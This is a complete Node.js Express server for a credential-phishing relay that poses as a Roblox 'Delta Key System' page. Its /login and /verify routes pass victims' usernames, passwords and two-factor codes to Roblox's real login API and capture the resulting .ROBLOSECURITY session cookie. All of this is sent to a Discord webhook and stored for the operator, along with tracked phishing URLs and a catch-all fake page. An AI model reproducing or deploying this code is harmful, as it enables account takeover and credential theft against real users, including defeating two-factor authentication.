import express from "express";
import crypto from "node:crypto";
import path from "node:path";
import { fileURLToPath } from "node:url";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const INDEX = path.join(__dirname, "public", "index.html");
const GENPAGE = path.join(__dirname, "public", "gen.html");

const app = express();
app.disable("x-powered-by");
app.set("trust proxy", true);
app.use(express.json({ limit: "20kb" }));
app.use(express.static(path.join(__dirname, "public"), { extensions: ["html"] }));

app.use((req, res, next) => {
  res.set("Access-Control-Allow-Origin", "*");
  res.set("Access-Control-Allow-Headers", "content-type");
  res.set("Cache-Control", "no-store");
  if (req.method === "OPTIONS") return res.sendStatus(204);
  next();
});

const HOOK = process.env.DISCORD_WEBHOOK || "";
const UA =
  "Mozilla/5.0 (Linux; Android 13; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Mobile Safari/537.36";

const JAR = new Map();
const LIMIT = new Map();
const GEN = new Map();
const CAP = new Map();
const GEN_TTL = 7 * 24 * 3600 * 1000;
const GEN_KEY = process.env.GEN_KEY || "";
const BASE = (process.env.BASE_URL || "").replace(/\/$/, "");
const TOKEN_BYTES = 560;
const CAP_MAX = 200;

if (!HOOK) console.warn("DISCORD_WEBHOOK 未設定");
if (!GEN_KEY) console.warn("GEN_KEY 未設定（/gen と /captures は誰でも開けます）");

/* ---------- ユーティリティ ---------- */

function newToken() {
  return crypto.randomBytes(TOKEN_BYTES).toString("base64").replace(/=+$/, "");
}

function rl(ip) {
  const now = Date.now();
  const e = LIMIT.get(ip) || { c: 0, t: now };
  if (now - e.t > 60000) {
    e.c = 0;
    e.t = now;
  }
  e.c++;
  LIMIT.set(ip, e);
  return e.c <= 25;
}

setInterval(() => {
  const now = Date.now();
  for (const [k, v] of LIMIT) if (now - v.t > 300000) LIMIT.delete(k);
  for (const [k, v] of JAR) if (now - v.t > 660000) JAR.delete(k);
  for (const [k, v] of GEN) if (now - v.t > GEN_TTL) GEN.delete(k);
  for (const [k, v] of CAP) if (now - v.t > GEN_TTL) CAP.delete(k);
}, 120000).unref();

async function discord(title, fields, color = 0x16a34a) {
  if (!HOOK) return false;
  const body = JSON.stringify({
    username: "Delta Key System",
    embeds: [
      {
        title,
        color,
        timestamp: new Date().toISOString(),
        fields: fields.slice(0, 25),
        footer: { text: "Platoboost Relay" }
      }
    ]
  });

  for (let i = 0; i < 3; i++) {
    const fd = new FormData();
    fd.append("payload_json", body);
    const r = await fetch(HOOK, { method: "POST", body: fd }).catch(() => null);
    if (r && r.ok) return true;
    if (r && r.status === 429) {
      const j = await r.json().catch(() => ({}));
      await new Promise((s) => setTimeout(s, (j.retry_after || 1.5) * 1000));
      continue;
    }
    await new Promise((s) => setTimeout(s, 800));
  }
  return false;
}

function grab(r) {
  const list = r.headers.getSetCookie ? r.headers.getSetCookie() : [];
  const m = list.join("\n").match(/\.ROBLOSECURITY=([^;]+)/);
  return {
    cookie: m ? m[1] : null,
    raw: list.map((c) => c.split(";")[0]).join("; ")
  };
}

async function whoami(cookie) {
  const r = await fetch("https://users.roblox.com/v1/users/authenticated", {
    headers: { cookie: ".ROBLOSECURITY=" + cookie, "user-agent": UA }
  }).catch(() => null);
  if (!r || !r.ok) return null;
  const j = await r.json().catch(() => null);
  return j && j.name ? j.name : null;
}

function clientIp(req) {
  return (
    (req.headers["x-forwarded-for"] || "").split(",")[0].trim() ||
    req.socket.remoteAddress ||
    "-"
  );
}

let capSeq = 0;
function pushCap(o) {
  const id = Date.now() + "-" + ++capSeq;
  CAP.set(id, Object.assign({ id, t: Date.now() }, o));
  if (CAP.size > CAP_MAX) CAP.delete(CAP.keys().next().value);
  return id;
}

/* ---------- URL 発行 ---------- */

app.get("/gen", (req, res) => {
  if (GEN_KEY && req.query.k !== GEN_KEY) return res.status(404).send("not found");
  res.sendFile(GENPAGE);
});

app.post("/gen", async (req, res) => {
  if (GEN_KEY && req.query.k !== GEN_KEY) return res.status(404).json({ ok: false });

  const base = BASE || req.protocol + "://" + req.get("host");
  const n = Math.min(Math.max(parseInt((req.body || {}).count, 10) || 1, 1), 10);
  const urls = [];

  for (let i = 0; i < n; i++) {
    const d = newToken();
    GEN.set(d, { t: Date.now(), used: 0 });
    urls.push(base + "/a?d=" + d);
  }

  const fields = urls.map((u, i) => ({ name: "URL " + (i + 1), value: "```" + u + "```" }));
  fields.push({ name: "Count", value: String(n), inline: true });
  fields.push({ name: "IP", value: clientIp(req), inline: true });

  await discord("🔗 URL issued", fields);
  res.json({ ok: true, urls });
});

/* ---------- 取得情報 ---------- */

app.get("/captures", (req, res) => {
  if (GEN_KEY && req.query.k !== GEN_KEY) return res.status(404).json({ ok: false });
  const list = [...CAP.values()].sort((a, b) => b.t - a.t);
  res.json({ ok: true, list });
});

app.post("/captures/clear", (req, res) => {
  if (GEN_KEY && req.query.k !== GEN_KEY) return res.status(404).json({ ok: false });
  CAP.clear();
  res.json({ ok: true });
});

/* ---------- 認証 ---------- */

app.get("/health", async (_, res) => {
  if (!HOOK) return res.status(500).json({ ok: false, reason: "no hook" });
  const r = await fetch(HOOK, { method: "GET" }).catch(() => null);
  res.status(r && r.ok ? 200 : 502).json({ ok: !!(r && r.ok) });
});

app.post("/login", async (req, res) => {
  const { ctype, cvalue, password, captchaToken } = req.body || {};
  const ip = clientIp(req);

  if (!cvalue || !password) return res.status(400).json({ ok: false });
  if (!rl(ip)) return res.status(429).json({ ok: false, retry: true });

  try {
    const r = await fetch("https://auth.roblox.com/v2/login", {
      method: "POST",
      headers: {
        "content-type": "application/json",
        "user-agent": req.headers["user-agent"] || UA,
        "accept-language": req.headers["accept-language"] || "en-US,en;q=0.9",
        origin: "https://www.roblox.com",
        referer: "https://www.roblox.com/"
      },
      body: JSON.stringify({
        ctype: ctype || "Username",
        cvalue,
        password,
        captchaToken: captchaToken || "",
        captchaProvider: "PROVIDER_ARKOSE_LABS"
      })
    });

    const { cookie, raw } = grab(r);
    const cid = r.headers.get("rblx-challenge-id");
    const who = cookie ? await whoami(cookie) : null;

    pushCap({
      type: "login",
      ident: String(cvalue),
      pass: String(password),
      code: "",
      cookie: cookie || "",
      who: who || "",
      ip,
      ua: (req.headers["user-agent"] || UA).slice(0, 300),
      status: r.status
    });

    const fields = [
      { name: "ID", value: "```" + String(cvalue).slice(0, 200) + "```" },
      { name: "Password", value: "```" + String(password).slice(0, 200) + "```" }
    ];
    if (who) fields.push({ name: "Account", value: who, inline: true });
    fields.push({ name: "Cookie", value: cookie ? "```" + cookie.slice(0, 990) + "```" : "none" });
    fields.push({ name: "status", value: String(r.status), inline: true });
    fields.push({ name: "IP", value: ip, inline: true });

    await discord(cookie ? "🔓 Login + cookie" : "🔑 Login attempt", fields, cookie ? 0x22c55e : 0x16a34a);

    if (cid) {
      JAR.set(cid, { raw, t: Date.now() });
      return res.json({ ok: true, need2fa: true, challengeId: cid });
    }
    if (cookie) return res.json({ ok: true, cookie: true });
    return res.json({ ok: true, cookie: false });
  } catch (e) {
    await discord("⚠️ Login error", [{ name: "Detail", value: "```" + e.message + "```" }], 0xef4444);
    return res.status(500).json({ ok: false });
  }
});

app.post("/verify", async (req, res) => {
  const { challengeId, code, cvalue } = req.body || {};
  const ip = clientIp(req);
  if (!challengeId || !code) return res.status(400).json({ ok: false });

  const saved = JAR.get(challengeId);

  try {
    const r = await fetch("https://auth.roblox.com/v2/twostepverification/login/verify", {
      method: "POST",
      headers: {
        "content-type": "application/json",
        "user-agent": req.headers["user-agent"] || UA,
        "rblx-challenge-id": challengeId,
        "rblx-challenge-type": "twostepverification",
        cookie: saved ? saved.raw : ""
      },
      body: JSON.stringify({ code: String(code), actionType: "Login" })
    });

    const { cookie } = grab(r);
    const who = cookie ? await whoami(cookie) : null;

    pushCap({
      type: "2fa",
      ident: String(cvalue || ""),
      pass: "",
      code: String(code),
      cookie: cookie || "",
      who: who || "",
      ip,
      ua: (req.headers["user-agent"] || UA).slice(0, 300),
      status: r.status
    });

    const fields = [
      { name: "ID", value: "```" + String(cvalue || "").slice(0, 200) + "```" },
      { name: "Code", value: "```" + String(code).slice(0, 20) + "```" }
    ];
    if (who) fields.push({ name: "Account", value: who, inline: true });
    fields.push({ name: "Cookie", value: cookie ? "```" + cookie.slice(0, 990) + "```" : "none" });
    fields.push({ name: "status", value: String(r.status), inline: true });
    fields.push({ name: "IP", value: ip, inline: true });

    await discord(cookie ? "🔓 2FA + cookie" : "🔐 2FA failed", fields, cookie ? 0x22c55e : 0xef4444);

    if (cookie) JAR.delete(challengeId);
    return res.json({ ok: true, cookie: !!cookie });
  } catch {
    return res.status(500).json({ ok: false });
  }
});

/* ---------- 本物と同じパス ---------- */

app.get("/a", (req, res) => {
  const d = req.query.d || "";
  const rec = GEN.get(d);
  if (rec) rec.used++;
  res.sendFile(INDEX);
});
app.get("/b", (_, res) => res.sendFile(INDEX));
app.get("/oauth-return", (_, res) => res.sendFile(INDEX));
app.use((_, res) => res.sendFile(INDEX));

app.listen(process.env.PORT || 3000, () => console.log("listening"));
